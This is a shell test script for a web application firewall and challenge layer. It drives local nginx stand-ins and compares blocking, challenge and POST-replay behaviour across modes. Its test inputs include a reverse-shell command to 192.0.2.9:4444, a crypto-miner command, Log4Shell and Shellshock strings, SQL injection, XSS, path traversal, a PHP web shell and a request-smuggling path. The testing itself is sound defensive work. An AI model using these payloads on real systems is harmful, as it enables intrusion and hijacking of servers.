/p -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36'
/own/p -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36'
/own/?add-to-cart=7 -A 'x/1 (compatible; sleepbot/1.1)'
/own/a?f=../../../../etc/passwd
/own/a?q=<script>alert(1)</script>
/wp-admin/admin-ajax.php?action=sneeit_articles_pagination&callback=system&args=id
/a?cmd=cat%20/etc/passwd
/a?x=bash%20-i%20%3E%26%20/dev/tcp/192.0.2.9/4444
/a?x=xmrig%20--donate-level%201%20stratum%2Btcp://pool.example:3333
/a?x=${jndi:ldap://a.example/b} -H 'X-A: () { :;}; /bin/id'
/a?q=php://input&b=eval(base64_decode(1)) -X HEAD -I
/a -A sqlmap/1.7
/challenge?q=php://input -A ''
/block/wp-login.php?q=php://input -H 'User-Agent;'
/p
EOF
    # what the daemon was told, a client's address by its last part, the fields of an object in no order
    sleep 1
    ht_same() { sed -E "s/$1\.example/H.example/g; s/(203\.0\.113|198\.51\.100|192\.0\.2|198\.18\.0)\.([0-9]+)/CLIENT.\2/g"; }
    for h in off cmp on all; do
        ht_same $h <"$R/ht.$h" >"$R/ht.a.$h"
        grep -aF "\"$h.example.com\"" "$R/htd/logs/t.log" | ht_same $h | while IFS= read -r l; do printf '%s %s\n' "${l%%\{*}" "$(tr '{},' '\n\n\n' <<<"${l#*\{}" | LC_ALL=C sort | paste -sd, -)"; done | LC_ALL=C sort >"$R/ht.t.$h"
        tail -n "+$((ht_lines + 1))" "$R/logs/access.log" | grep -aF " host=$h.example.com " | grep -aoE " (client|method|uri|status|up|pass|mwhy|sch|xfp_out|ucache)=(\"[^\"]*\"|[^ ]*)" | paste -sd' ' | sed 's/  client=/\n client=/g' \
            | ht_same $h | LC_ALL=C sort >"$R/ht.l.$h"
        # (the line of the Lua has where it was written in front)
        tail -n "+$((ht_errs + 1))" "$R/logs/error.log" | grep -aE "(host=\"?$h\.example\.com|client: |ip=)" | grep -aE "host: \"$h\.example\.com" | grep -aoE '\[(info|warn|notice|error)\].*(\[cfm\] (waf_|login_|cart_|block|challenge|throttle|clam).*|\[cfm_waf\] evidence.*), client: ' \
            | sed -E 's/^(\[[a-z]+\]).*(\[cfm(_waf)?\] )/\1 \2/; s/(, client: ).*//; s/ while .*//' | ht_same $h | LC_ALL=C sort >"$R/ht.e.$h" || true
    done
    ht_diff() { [ "$(cat "$1")" = "$(cat "$2")" ] || LC_ALL=C sort "$1" "$2" | uniq -u | head -8 | cut -c1-900 | sed 's/^/        /'; }
    ht_1="$(ht_flow)"
    for h in cmp on all; do for x in "a the answers 80" "t what the daemon hears 50" "l the access log 78" "e the error log 50"; do
        ht_f="${x%% *}"; x="${x#* }"
        check "the WAF's hits: ${x% *}, by cfm.lua alone and $h ($(wc -l <"$R/ht.$ht_f.$h"))" bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge "$3" ]' _ "$R/ht.$ht_f.off" "$R/ht.$ht_f.$h" "${x##* }"
        ht_diff "$R/ht.$ht_f.off" "$R/ht.$ht_f.$h"
    done; done
    # every end was there, or it proves nothing
    for x in 'HTTP/[0-9.]+ 403.*x-cfm-action: block(\||$)' 'x-cfm-action: block_pc' 'x-cfm-action: challenge(\||$)' 'x-cfm-action: logonly(\||$)' 'x-cfm-action: logonly_pc' \
        'location: /evil\.example/' 'direct.*cart_crawl_redirect' 'set-cookie: cfm_clearance=ANOTHER.*allow_cookie'; do
        check "the WAF's hits: there was one of: $x" grep -qiE "$x" "$R/ht.a.all"
    done
    for x in l:' up=cfm_block_rule ' t:'"site_modes":' t:'"fingerprint":"1|TLSv1' t:'"also_rule_ids":' t:' /nginx/observe ' e:'[cfm_waf] evidence '; do
        check "the WAF's hits: and something with ${x#*:} ($(grep -acF -e "${x#*:}" "$R/ht.${x%%:*}.all" || true))" grep -qaF -e "${x#*:}" "$R/ht.${x%%:*}.all"
    done
    echo "  ends: $(grep -oiE 'x-cfm-action: [a-z_]+' "$R/ht.a.all" | tr 'A-Z' 'a-z' | sort | uniq -c | awk '{ printf "%s %s, ", $3, $1 }')"
    echo "  $ht_1"
    ht_d() { echo $(($(ht_n "$ht_1" "$1") - $(ht_n "$ht_0" "$1"))); }
    check "the WAF's hits: compared, all would have been the same here ($(ht_d hit_same), $(ht_d hit_differ) not)" test "$(ht_d hit_same)" -ge 110 -a "$(ht_d hit_differ)" = 0
    [ "$(ht_d hit_differ)" = 0 ] || grep -ah 'hit_differ' "$R"/logs/error.log | sed 's/.*hit_differ/        hit_differ/; s/ while .*//' | cut -c1-300 | sort | uniq -c | sort -rn | head -12
    check "the WAF's hits: cfm-edge did its own ($(ht_d hit_done) done, $(ht_d hit_told) told, $(ht_d hit_untold) not, $(ht_d get_failed) failed)" \
        test "$(ht_d hit_done)" -ge 55 -a "$(ht_d hit_told)" -ge 55 -a "$(ht_d hit_untold)" = 0 -a "$(ht_d get_failed)" = 0
    # one window for both: a client's GET, which cfm-edge does, and its POST, which cfm.lua does; and the other way round
    : >"$R/htd/logs/t.log"
    ht_hit() { curl -s -o /dev/null --max-time 5 --interface 127.0.0.77 -H 'Host: all.example.com' -H "CF-Connecting-IP: 198.18.0.$1" "${@:2}" 'http://127.0.0.1:9080/a?q=1%20union%20select%201,2' || true; }
    ht_hit 201; ht_hit 201 -d a=1; ht_hit 202 -d a=1; ht_hit 202; sleep 0.5
    ht_x="$(for i in 201 202; do grep -aF "\"198.18.0.$i\"" "$R/htd/logs/t.log" | grep -acF ' /nginx/ip ' || true; done | paste -sd' ')"
    check "the WAF's hits: a client is told of once, whoever had its requests ($ht_x)" test "$ht_x" = "1 1"
    # an unblock: a client that the daemon was told of is told of anew at its next hit, a refused one and a challenged one, by cfm.lua and by cfm-edge
    ht_purge() { curl -s --max-time 5 -X POST -H "X-CFM-Token: $ht_tok" -H "X-CFM-Purge-IP: $1" http://127.0.0.1:9080/cfm-admin/purge-ip | grep -oE '"wafpush":[0-9]+' | cut -d: -f2 || true; }
    : >"$R/htd/logs/t.log"; ht_x=""
    for h in off all; do for ht_q in 'q=1%20union%20select%201,2' 'q=<script>alert(1)</script>'; do for ht_c in 203.0.113 2001:db8:77:; do
        # (<client> has the hits, <its neighbour> is unblocked: the same address, or of IPv6 one of the same /64)
        ht_i=$((ht_i + 1)); ht_who="$ht_c.$ht_i"; ht_free="$ht_who"
        [ "$ht_c" = 203.0.113 ] || { ht_who="$ht_c$ht_i::1"; ht_free="$ht_c$ht_i::2"; }
        for ht_n in 1 2 free 3 4; do
            if [ "$ht_n" = free ]; then ht_x="$ht_x $(ht_purge "$ht_free")/"; continue; fi
            curl -s -g -o /dev/null --max-time 5 --interface 127.0.0.77 -H "Host: $h.example.com" -H "CF-Connecting-IP: $ht_who" "http://127.0.0.1:9080/a?$ht_q" || true
        done
        sleep 0.2
        ht_x="$ht_x$(grep -aF "\"$ht_who\"" "$R/htd/logs/t.log" | grep -acF ' /nginx/ip ' || true)"
    done; done; done
    check "the WAF's hits: an unblock has a client's next hit told again (what it said / how many of four hits were told:$ht_x)" test "$ht_x" = " 1/2 1/2 1/2 1/2 1/2 1/2 1/2 1/2"
    check "the WAF's hits: and says of a client without a hit that there was none" test "$(ht_purge 203.0.113.251)" = 0
    "$BIN" -p "$R/htd/" -c "$R/htd/nginx.conf" -s stop; sleep 0.5; rm -f "$ht_live" "$R/spare/cfm_nginx.sock"
    mid_check "the WAF's hits" 150 "$ht_tok"
    else bad "the WAF's hits: the stand-ins do not start"; sed 's/^/        /' "$R/htd/start.log"; fi
    cp "$R/ht.trusted" "$R/conf/trusted_proxies.conf"; cp "$R/ht.conf" "$R/conf/nginx.conf"
    rm -f "$R/conf/cfm-middle.conf" "$R/lib/edge-node.policy" "$R/lib/edge-tables.bin" "$R/lib/waf-excludes.policy" "$R/conf/cfm-flow.conf" "$R/conf/cfm-ask.conf" "$R/lib/lua/cfm_bridge_token.lua"
    fi
fi

# A POST through a challenge (cfm_post, NATIVE-FLOW.md step 4), through CFM's real configuration, by three hosts: cfm.lua alone, compared
# with cfm-edge, and cfm-edge itself. The stand-in for the daemon challenges whoever has not solved it (the user agent says so), and an
# origin writes down what reaches it: the POST as it was sent.
if grep -qE '^[[:space:]]*cfm_post[[:space:]]' "$R/conf/nginx.conf"; then
    ps_live=/var/run/cfm/cfm_nginx.sock
    if [ -e "$ps_live" ]; then bad "a POST through a challenge: $ps_live is there: a live node?"; else
    ps_tok="the-challenged-post-check-of-this-run-only-0123456789"
    printf 'return "%s"\n' "$ps_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    printf '%s\n' "off.example.com off;" "on.example.com on;" >"$R/conf/cfm-post.conf"
    echo '"~." on;' >"$R/conf/cfm-flow.conf"
    mkdir -p "$R/psd/logs" "$(dirname "$ps_live")"
    cat >"$R/psd/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/psd/nginx.pid;
error_log $R/psd/logs/error.log;
events {}
http {
    log_format o escape=none '\$host|\$request_method \$request_uri|\$content_type|\$content_length|\$request_body';
    access_log off;
    client_body_buffer_size 1m;
    client_max_body_size 8m;
    map \$arg_ua \$said {
        default '{"clrrv":0,"ip_action":"allow","vhost_action":"allow"}';
        "~unsolved" '{"clrrv":0,"ip_action":"allow","vhost_action":"challenge"}';
    }
    server {
        listen unix:$ps_live;
        location = /nginx/decision { default_type application/json; return 200 \$said; }
        location / { return 200 '{}'; }
    }
    server {
        listen 127.0.0.1:80;
        listen 127.0.0.1:443 ssl;
        ssl_certificate $R/lib/certs/selfsigned/fullchain.pem;
        ssl_certificate_key $R/lib/certs/selfsigned/privkey.pem;
        access_log $R/psd/logs/o.log o;
        location / { proxy_set_header Content-Type \$content_type; proxy_pass http://127.0.0.1:8398; }
    }
    server { listen 127.0.0.1:8398; location / { return 200 "the site\n"; } }
}
EOF
    if "$BIN" -p "$R/psd/" -c "$R/psd/nginx.conf" 2>"$R/psd/start.log"; then
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    ps_st() { curl -s -m 5 -H "X-CFM-Token: $ps_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"post":{[^}]*}' || true; }
    ps_n() { grep -oE "\"$2\":[0-9]+" <<<"$1" | cut -d: -f2 || true; }
    sleep 11    # each worker's Lua keeps the token before this one for up to 10 s
    ps_ask() { # host, scheme://host:port/path, client, user agent, more
        curl -sk --max-time 8 --interface 127.0.0.77 --resolve "$1:9080:127.0.0.1" --resolve "$1:9043:127.0.0.1" -H "CF-Connecting-IP: $3" -A "$4" "${@:5}" "$2" || true
    }
    head -c 300000 /dev/zero | tr '\0' 'z' >"$R/psd/large"
    : >"$R/psd/logs/o.log"; ps_bad=0; ps_all=0
    while IFS='|' read -r ps_path ps_type ps_data; do
        for u in http:9080 https:9043; do
            for h in off cmp on; do
                b="${u%:*}://$h.example.com:${u#*:}"; ps_all=$((ps_all + 1))
                # 303 to the challenge, which has the address to go on to, and in it the token
                l="$(ps_ask $h.example.com "$b$ps_path" 203.0.113.61 unsolved -o /dev/null -w '%{http_code} %{redirect_url}' -H "Content-Type: $ps_type" --data-binary "$ps_data")"
                n="$(sed -n 's/^303 .*[?]next=//p' <<<"$l")"; n="$(printf '%b' "${n//%/\\x}")"
                t="$(grep -oE 'cfm_rt=[0-9a-z]+$' <<<"$n" | cut -d= -f2 || true)"
                case "$h:${#t}" in off:32 | cmp:32 | on:38) ;; *) ps_bad=$((ps_bad + 1)); echo "        $h $ps_path: no token: $l" ;; esac
                # somebody else has it first, and gets the page
                ps_ask $h.example.com "$b$n" 203.0.113.62 solved -g --path-as-is -o /dev/null
                got="$(ps_ask $h.example.com "$b$n" 203.0.113.61 solved -g --path-as-is)"
                [ "$got" = "the site" ] || { ps_bad=$((ps_bad + 1)); echo "        $h $ps_path: [$got]"; }
                # once
                ps_ask $h.example.com "$b$n" 203.0.113.61 solved -g --path-as-is -o /dev/null
            done
        done
    done <<EOF
/contact.php|application/x-www-form-urlencoded|name=a&text=%CE%B1+b
/contact|application/json|{"a":[1,2],"b":"x y"}
/f/%CE%B1%CE%B2.php?x=1&y=%20z|text/plain; charset=UTF-8|abc
/ticket/reply?id=5&id=6|multipart/form-data; boundary=XX|@$R/psd/large
/save?cfm_nc=7&b=2|application/x-www-form-urlencoded|a=1
EOF
    sleep 0.3
    ps_o() { grep -aE "^$1\.example\.com\|" "$R/psd/logs/o.log" | sed -E "s/^$1\.example/H.example/; s/cfm_rt=[0-9a-z]+/cfm_rt=TOKEN/" | LC_ALL=C sort; }
    for h in off cmp on; do ps_o $h >"$R/ps.$h"; done
    ps_posts() { grep -acE '^H\.example\.com\|POST ' "$1" || true; }
    ps_now="$(ps_st)"; echo "  ${ps_now:-no post}"
    check "a POST through a challenge: kept, and the site's page after it ($ps_all by three hosts, $ps_bad not)" test "$ps_bad" = 0 -a "$ps_all" = 30
    check "a POST through a challenge: once each, to its owner ($(ps_posts "$R/ps.off") by cfm.lua, $(ps_posts "$R/ps.on") by cfm-edge)" \
        test "$(ps_posts "$R/ps.off")" = 10 -a "$(ps_posts "$R/ps.cmp")" = 10 -a "$(ps_posts "$R/ps.on")" = 10
    # what the site gets from cfm-edge is what was sent (cfm.lua: nginx's own spelling of the path; cfm_nc has left both)
    ps_sent() { grep -aF -- "$1" "$R/ps.on" | grep -c '^H' || true; }
    check "a POST through a challenge: byte for byte what was sent" test \
        "$(ps_sent '|POST /contact.php|application/x-www-form-urlencoded|20|name=a&text=%CE%B1+b')" = 2 -a \
        "$(ps_sent '|POST /contact|application/json|21|{"a":[1,2],"b":"x y"}')" = 2 -a \
        "$(ps_sent '|POST /f/%CE%B1%CE%B2.php?x=1&y=%20z|text/plain; charset=UTF-8|3|abc')" = 2 -a \
        "$(ps_sent '|POST /ticket/reply?id=5&id=6|multipart/form-data; boundary=XX|300000|zzz')" = 2 -a \
        "$(ps_sent '|POST /save?b=2|application/x-www-form-urlencoded|3|a=1')" = 2
    cut -c1-160 "$R/ps.on" | grep -a '|POST ' | uniq | sed 's/^/        /'
    check "a POST through a challenge: the same by all three" bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(cat "$1")" = "$(cat "$3")" ]' _ "$R/ps.off" "$R/ps.cmp" "$R/ps.on"
    [ "$(cat "$R/ps.off")" = "$(cat "$R/ps.on")" ] || LC_ALL=C sort "$R/ps.off" "$R/ps.on" | uniq -u | cut -c1-200 | head -8 | sed 's/^/        /'
    check "a POST through a challenge: the comparison finds no difference" \
        test "$(ps_n "$ps_now" same)" = 10 -a "$(ps_n "$ps_now" differ)" = 0 -a "$(ps_n "$ps_now" failed)" = 0 -a "$(ps_n "$ps_now" back)" = 10 -a "$(ps_n "$ps_now" waiting)" = 0
    # the WAF reads what comes back as if it had been sent just now: what it challenged is refused, for this client has no clearance
    ps_waf=""
    for h in off on; do
        l="$(ps_ask $h.example.com "http://$h.example.com:9080/w.php" 203.0.113.61 solved -o /dev/null -w '%{http_code} %{redirect_url}' --data-binary 'q=<script>alert(1)</script>')"
        n="$(sed -n 's/^303 .*[?]next=//p' <<<"$l")"
        ps_waf="$ps_waf ${l%% *}"
        [ -z "$n" ] || ps_waf="$ps_waf $(ps_ask $h.example.com "http://$h.example.com:9080$(printf '%b' "${n//%/\\x}")" 203.0.113.61 solved -g -o /dev/null -w '%{http_code}')"
    done
    check "a POST through a challenge: the WAF reads it again when it comes back ($ps_waf)" test "$ps_waf" = " 303 403 303 403"
    # a line end in the path stays one in the address, whatever the GET that comes for it looks like
    ps_cut='/x%20HTTP/1.1%0d%0aHost:%20b%0d%0a%0d%0aGET%20/smuggled%20HTTP/1.1%0d%0aX:%20z'
    for h in off on; do
        for g in '/a?cfm_nc=1&' "$ps_cut?cfm_nc=1&" "$ps_cut?" ABSOLUTE; do
            n="$(ps_ask $h.example.com "http://$h.example.com:9080$ps_cut?cfm_nc=2" 203.0.113.61 unsolved -g --path-as-is -o /dev/null -w '%{redirect_url}' -H 'Content-Type: text/plain' --data-binary cut)"
            t="$(sed -E 's/.*cfm_rt%3D([0-9a-z]+)$/\1/' <<<"$n")"
            if [ "$g" = ABSOLUTE ]; then
                ps_ask $h.example.com "http://$h.example.com:9080/" 203.0.113.61 solved --request-target "http://$h.example.com?cfm_rt=$t" -o /dev/null
            else ps_ask $h.example.com "http://$h.example.com:9080${g}cfm_rt=$t" 203.0.113.61 solved -g --path-as-is -o /dev/null; fi
        done
    done
    sleep 0.3
    check "a POST through a challenge: no line end in an address reaches the site as one ($(grep -ac '|cut$' "$R/psd/logs/o.log" || true) came back)" \
        bash -c 'grep -aq "^on.example.com|POST /x%20HTTP/1.1%0.*|cut$" "$1" && ! grep -aqE "smuggled HTTP|^[a-z.]+\|GET /smuggled" "$1"' _ "$R/psd/logs/o.log"
    mid_check "a POST through a challenge" 100 "$ps_tok"
    "$BIN" -p "$R/psd/" -c "$R/psd/nginx.conf" -s stop; sleep 0.5
    else bad "a POST through a challenge: no daemon and origin: $(head -3 "$R/psd/start.log")"; fi
    rm -f "$ps_live" "$R/conf/cfm-flow.conf" "$R/conf/cfm-post.conf" "$R/lib/lua/cfm_bridge_token.lua"
    fi
fi

# Requests with a body (NATIVE-FLOW.md step 5.6), through CFM's real configuration, rules and Lua: every request by three hosts, cfm.lua alone (off), cfm.lua with what cfm-edge
# would have read, asked and handed over held against it (on), and cfm-edge itself (whole). Each host has clients of its own. The answers with all their headers, the lines in
# both logs, what the daemon hears, what ClamAV gets, and all that the site gets, its headers and the sum of the body, have to be the same.
if grep -q cfm_waf_settings_v1 "$CFM/configs/lua/cfm_waf_native_request.lua" 2>/dev/null; then
    bo_live=/var/run/cfm/cfm_nginx.sock; bo_pend=/var/lib/cfm/scanner/pending
    if [ -e "$bo_live" ] || [ -e /var/lib/cfm/scanner ]; then bad "with a body: $bo_live or /var/lib/cfm/scanner is there: a live node?"; else
    bo_tok="the-requests-with-a-body-check-of-this-run-only-01234"
    printf 'return "%s"\n' "$bo_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    printf '%s\n' "off.example.com off;" "on.example.com on;" "whole.example.com whole;" >"$R/conf/cfm-middle.conf"
    # (which form cfm-edge keeps is the same by all three, as on every node: what it is called in the log is the section before this one's)
    echo '"~." on;' >"$R/conf/cfm-post.conf"
    echo '"~." on;' >"$R/conf/cfm-flow.conf"; echo '"~." on;' >"$R/conf/cfm-ask.conf"
    bo_rows="$(printf 's %s\n' 'cookie_refresh 1' 'cookie_life 3600' 'cadence 1' 'policies 1' 'site_cache 1' 'micro_cache 1'; echo 'w on'; echo 'end 7')"
    bo_about="1 $(date +%s)"
    printf 'CFMNODE1 %s %s\n%s\n' "$bo_about" "$(printf '%s\n%s\n' "$bo_about" "$bo_rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$bo_rows" >"$R/lib/edge-node.policy"
    chmod 0644 "$R/lib/edge-node.policy"
    tab_file="$(dirname "$0")/front.bin" tab_at "$(date +%s)" "$R/lib/edge-tables.bin"
    # below /own/ the site sets what a rule does
    wx_put 21 "$(printf 'e path logonly 0 1 0 0 0 /own/\nr 302\nend 1')"
    cp "$R/conf/nginx.conf" "$R/bo.conf"; sed -i -E '0,/^error_log /s/^(error_log +[^ ;]+)[^;]*;/\1 info;/' "$R/conf/nginx.conf"
    # where a small upload lies that its visitor waits with: the Lua's, moved as all of its paths, and cfm-edge's own
    mkdir -p "$R/bod/logs" "$(dirname "$bo_live")" "$R/lib/scanner/pending" "$bo_pend"; chmod 0777 "$R/lib/scanner/pending" "$bo_pend"; chmod 0755 "$R/lib/scanner"
    # a directory of this check's own for what is handed over, one for each mode
    bo_up() { mkdir -p "$R/bod/$1"; chmod 0777 "$R/bod/$1"; printf 'cfm-uploads 1\ndir %s\nmax 104857600\nall %s\nend\n' "$R/bod/$1" "$1" >"$UP.conf"; }
    cp "$UP.conf" "$R/bo.up"; bo_up scan
    : >"$R/bod/logs/o.log"; : >"$R/bod/logs/s.log"; chmod 0666 "$R"/bod/logs/?.log; chmod 0755 "$R/bod" "$R/bod/logs"
    cat >"$R/bod/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/bod/nginx.pid;
error_log $R/bod/logs/error.log;
events {}
http {
    log_format t escape=none '\$request_method \$request_uri \$content_type \$http_x_cfm_token \$request_body';
    access_log off;
    client_body_buffer_size 8m; client_max_body_size 0;
    map \$arg_ua \$vhost { default allow; "~unsolved" challenge; }
    map \$arg_uri \$ip { default allow; "~^%2Fblock" block; }
    init_by_lua_block {
        function read()
            ngx.req.read_body()
            local b, f = ngx.req.get_body_data() or "", ngx.req.get_body_file()
            if f then f = io.open(f, "rb") b = f:read("*a") f:close() end
            return b
        end
        function write(name, l) local f = assert(io.open("$R/bod/logs/" .. name, "a")) f:write(l, "\n") f:close() end
    }
    server {
        listen unix:$bo_live;
        listen unix:$R/spare/cfm_nginx.sock;
        location = /nginx/decision { default_type application/json; return 200 '{"clrrv":0,"ip_action":"\$ip","vhost_action":"\$vhost"}'; }
        # ClamAV's word, and what it was shown
        location = /nginx/upload/scan { content_by_lua_block {
            local j = require("cjson").decode(read())
            local f = io.open(j.body_file, "rb")
            local all = f and f:read("*a") or "no file"
            if f then f:close() end
            if j.already_copied then os.remove(j.body_file) end
            local l = { "already_copied=" .. tostring(j.already_copied == true), "file=" .. #all .. " " .. ngx.md5(all) }
            -- (a field that is empty is as one that is not there)
            for k, v in pairs(j) do if k ~= "body_file" and k ~= "already_copied" and v ~= "" then l[#l + 1] = k .. "=" .. tostring(v) end end
            table.sort(l)
            write("s.log", "waited {" .. table.concat(l, ",") .. "}")
            local a = all:find("EICAR", 1, true) and '{"block":true,"verdict":"infected","signature":"Test-File"}' or '{"block":false,"verdict":"clean"}'
            ngx.header["Content-Length"] = #a ngx.print(a)
        } }
        location / { access_log $R/bod/logs/t.log t; proxy_pass http://127.0.0.1:8397; }
    }
    server { listen 127.0.0.1:8397; location / { return 200 '{}'; } }
    server {
        listen 127.0.0.1:80;
        listen 127.0.0.1:443 ssl;
        ssl_certificate $R/lib/certs/selfsigned/fullchain.pem;
        ssl_certificate_key $R/lib/certs/selfsigned/privkey.pem;
        location / { content_by_lua_block {
            local b, l = read(), {}
            for k, v in pairs(ngx.req.get_headers(0)) do l[#l + 1] = k .. "=" .. (type(v) == "table" and table.concat(v, ",") or v) end
            table.sort(l)
            write("o.log", ngx.var.request .. " " .. ngx.var.scheme .. " [" .. table.concat(l, "|") .. "] " .. #b .. " " .. ngx.md5(b))
            ngx.say("the site")
        } }
    }
}
EOF
    if "$BIN" -p "$R/bod/" -c "$R/bod/nginx.conf" 2>"$R/bod/start.log"; then
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    # each worker's Lua keeps the token before this one for up to 10 s, and says what the node sets at its first request
    sleep 11
    for _ in $(seq 1 24); do curl -s -o /dev/null --max-time 5 --interface 127.0.0.77 -H 'CF-Connecting-IP: 203.0.113.250' -H 'Host: off.example.com' http://127.0.0.1:9080/ & done; wait
    bo_flow() { curl -s -m 5 -H "X-CFM-Token: $bo_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' || true; }
    bo_n() { grep -oE "\"$2\":[0-9]+" <<<"$1" | cut -d: -f2 || true; }
    bo_cookie() {   # <host> <client>
        local exp mac; exp=$(($(date +%s) + 600))
        mac="$(printf '1|%s|%s|%s|web|bm9uY2U' "$exp" "$2" "$1" | openssl dgst -sha256 -hmac "$bo_tok" -r | cut -d' ' -f1)"
        printf '{"v":"1","exp":%s,"ip":"%s","host":"%s","scope":"web","nonce":"bm9uY2U","hmac":"%s"}' "$exp" "$2" "$1" "$mac" | base64 -w0 | tr '+/' '-_' | tr -d =
    }
    # (none of them was here before: the daemon hears of a cleared client once in two minutes)
    bo_net() { case $1 in off) echo 198.18.5 ;; on) echo 198.18.6 ;; whole) echo 198.18.7 ;; esac; }
    # <host> <client> <solved> <where: https:9043 or http:9080> <path> <curl's arguments, for eval>: the answer, in one line
    bo_ask() {
        local h="$1.example.com" ip c arg; ip="$(bo_net "$1").$2"
        arg=(-H "CF-Connecting-IP: $ip")
        if [ "$3" = yes ]; then c="$(bo_cookie "$h" "$ip")"; arg+=(-H "Cookie: a=b; cfm_clearance=$c"); fi
        eval "curl -sk -i --path-as-is -g --max-time 9 --interface 127.0.0.77 --resolve $h:${4#*:}:127.0.0.1 \"\${arg[@]}\" $6 '${4%:*}://$h:${4#*:}$5'" 2>/dev/null \
            | tr -d '\r' | grep -aviE '^(date:|$|HTTP/[0-9.]+ 100)' | LC_ALL=C sort | paste -sd'|' || true
    }
    # (a token of the Lua's is shorter than one of cfm-edge's, and the length of an address with it is no matter)
    bo_same() { sed -E "s/$1\.example/H.example/g; s/198\.18\.[567]\.([0-9]+)/CLIENT.\1/g; s/cfm_clearance=[A-Za-z0-9_-]{100,}/cfm_clearance=ANOTHER/g; s/cfm_rt(=|%3D)n?[0-9a-f]{32,37}/cfm_rt\1TOKEN/g"; }
    B="$R/bod"
    head -c 40000 /dev/zero | tr '\0' 'z' >"$B/z40"; head -c 600000 /dev/zero | tr '\0' 'y' >"$B/y600"; head -c 3000000 /dev/zero | tr '\0' 'x' >"$B/x3m"
    printf '<?php system($_GET[1]); ?>' >"$B/shell.php"; printf 'hello' >"$B/a.txt"; printf 'EICAR' >"$B/virus.txt"; { cat "$B/x3m"; printf EICAR; } >"$B/virus.bin"
    printf '<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params></params></methodCall>' >"$B/multi.xml"
    bo_0="$(bo_flow)"; : >"$B/logs/t.log"; : >"$B/logs/o.log"
    bo_lines="$(wc -l <"$R/logs/access.log")"; bo_errs="$(wc -l <"$R/logs/error.log")"
    for h in off on whole; do : >"$R/bo.a.$h"; done
    bo_i=99
    bo_all() {  # <solved> <path> <arguments>: by all three hosts
        local u=https:9043 h; bo_i=$((bo_i + 1)); [ $((bo_i % 3)) != 0 ] || u=http:9080
        for h in off on whole; do bo_ask $h $bo_i "$1" $u "$2" "$3" >"$R/bo.now.$h" & done; wait
        for h in off on whole; do bo_same $h <"$R/bo.now.$h" | sed "s#^#$bo_i $1 $2: #" >>"$R/bo.a.$h"; done
    }
    while read -r bo_path bo_more; do
        for bo_solved in no yes; do bo_all $bo_solved "$bo_path" "$bo_more"; done
    done <<'EOF'
/contact.php -d 'name=a&text=%CE%B1+b'
/contact -d 'name=a&text=%CE%B1+b' -A 'said "é" \x'
/contact -d 'name=a' -H 'Transfer-Encoding: chunked'
/contact.php -d 'name=a' -H 'Transfer-Encoding: chunked' --http1.1
/contact -X POST -d ''
/contact -X POST
/contact -d a=1 -H 'Content-Type;'
/api/v1/x -H 'Content-Type: application/json' -d '{"a":[1,2],"b":"x y"}'
/p -H 'Content-Type: application/json; charset=utf-8' --data-binary @$B/z40
/p --data-binary @$B/z40
/p.php --data-binary @$B/y600
/wp-login.php -d 'log=admin&pwd=x'
/xmlrpc.php -H 'Content-Type: text/xml' --data-binary @$B/multi.xml
/p -d 'q=<script>alert(1)</script>'
/own/p -d 'q=<script>alert(1)</script>'
/p -d "id=1' union select 1,2,3-- -"
/p?x=1 -d 'cmd=cat /etc/passwd'
/p -H 'Content-Type: application/json' -d '{"a":"../../../../etc/passwd"}'
/p -d 'x=${jndi:ldap://a.example/b}' -H 'Referer: https://r.example/'
/.env -d a=1
/a?cmd=cat%20/etc/passwd -d a=1
/a?x=bash%20-i%20%3E%26%20/dev/tcp/192.0.2.9/4444 -d a=1
/a?x=xmrig%20--donate-level%201%20stratum%2Btcp://pool.example:3333 -F "f=@$B/a.txt"
/upload.php -F "f=@$B/a.txt" -F 'b=1'
/upload -F "f=@$B/shell.php;filename=x.php"
/upload -F "f=@$B/shell.php;filename=x.jpg;type=image/jpeg"
/upload -F "f=@$B/z40;filename=z.pdf" -F "g=@$B/a.txt;filename=\"a b.txt\""
/upload.php -F "f=@$B/x3m;filename=x.zip"
/wp-admin/async-upload.php -F "async-upload=@$B/y600;filename=y.png;type=image/png" -F name=y.png
/x.zip -H 'Content-Type: application/octet-stream' --data-binary @$B/y600 -H 'Transfer-Encoding: chunked'
/raw -X PUT -H 'Content-Type: application/octet-stream' --data-binary @$B/x3m
/raw.php -X PUT -H 'Content-Type: application/json' -d '{"q":"<script>"}'
/doc -X PATCH -H 'Content-Type: text/plain' -d 'x'
/doc -X DELETE -d 'a=1%20union%20select%201'
/doc -X GET -d 'a=1'
/doc -X GET -H 'Content-Type: application/json'
/doc -X OPTIONS
/doc -X PROPFIND -H 'Content-Type: text/xml' -d '<a/>'
/style.css -d 'a=1'
/style.css -d 'q=<script>alert(1)</script>'
/soap/default?services=a -H 'Content-Type: application/octet-stream' -d 'x'
/block/p -d a=1
/p -d a=1 -H 'Content-Type: text/plain' -H 'Content-Type: application/json'
/admin/save -d a=1 -H 'X-HTTP-Method-Override: DELETE'
/f/%CE%B1%CE%B2?x=1&y=%20z -d abc -A unsolved
/big -A unsolved --data-binary @$B/y600
/pic -A unsolved -H 'Content-Type: image/png' -d x
/file -A unsolved -F "f=@$B/a.txt"
/p -A unsolved -X DELETE -d a=1
EOF
    # a form that is challenged, and the whole way round: another client has it first, then its own, then again
    bo_next() {     # <host> <client> <path> <arguments>: where the challenge will send its visitor on to
